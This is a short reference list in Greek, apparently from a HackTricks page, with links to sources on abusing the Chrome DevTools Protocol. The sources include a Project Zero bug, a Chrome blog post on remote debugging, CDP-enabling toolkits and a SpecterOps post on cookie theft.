- [13] [Google Project Zero, ζήτημα 1944 (ανιχνευτής σφαλμάτων Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Αλλαγές στους διακόπτες απομακρυσμένου εντοπισμού σφαλμάτων για βελτίωση της ασφάλειας - Chrome για προγραμματιστές](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Εισαγωγή CDP σε ένα πρόγραμμα περιήγησης Edge που εκτελείται: Μια εις βάθος ματιά στην καταγραφή οργάνων προγράμματος περιήγησης κατά την εκτέλεση](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Η επιστροφή του Cookie Monster](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
